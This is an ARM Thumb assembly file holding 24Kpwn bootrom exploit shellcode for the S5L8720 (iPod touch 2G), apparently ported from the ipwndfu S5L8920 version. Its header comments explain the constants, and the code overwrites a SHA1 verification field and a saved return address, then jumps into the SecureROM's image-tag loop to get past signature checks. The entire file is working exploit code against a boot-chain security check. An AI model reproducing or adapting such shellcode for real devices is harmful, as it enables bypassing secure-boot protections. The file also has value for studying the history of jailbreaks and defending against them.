@ 24Kpwn shellcode for S5L8720 (iPod touch 2G) old bootrom, iBoot-240.x.
@ Same exploit as the s5l8920 shellcode (axi0mX/ipwndfu 24Kpwn-shellcode.S);
@ the constants are the s5l8720 analogs, derived from the iBoot-240.4 SecureROM
@ and a known-good 24Kpwn LLB:
@   NEW_PC  0x1e61  - image3 tag-loop epilogue (byte-identical to the 8920 one)
@   NEW_LR  0x22cd  - resume at the movs r5,#0 (0x22cc) after a passing tag loop, else the load fails at 0x2302
@   SHA1_DWORD_ADDRESS/VALUE - the SHA1 descriptor output field at base+0x240fc
@   NEW_LR_ADDRESS - saved-pc stack slot (stack scratch 0x2202fe24 + 0x74)
@ Credit: 24Kpwn (0x24000 segment overflow) by chronic, CPICH, ius,
@ MuscleNerd, Planetbeing, pod2g, posixninja, et al.

.set SHA1_DWORD_ADDRESS, 0x220240fc
.set SHA1_DWORD_VALUE,   0x38000040
.set NEW_LR_ADDRESS,     0x2202fe98
.set NEW_LR_VALUE,       0x22cd
.set NEW_PC_VALUE,       0x1e61

.text
.code 16
.thumb_func
.global _start
_start:
    ldr  r0, =SHA1_DWORD_ADDRESS
    ldr  r1, =SHA1_DWORD_VALUE
    str  r1, [r0]                    @ *SHA1_DWORD_ADDRESS = SHA1_DWORD_VALUE
    ldr  r0, =NEW_LR_ADDRESS
    movw r1, #NEW_LR_VALUE
    str  r1, [r0]                    @ *NEW_LR_ADDRESS = NEW_LR_VALUE
    add  sp, sp, #0x48
    movw r0, #NEW_PC_VALUE
    bx   r0                          @ goto NEW_PC_VALUE
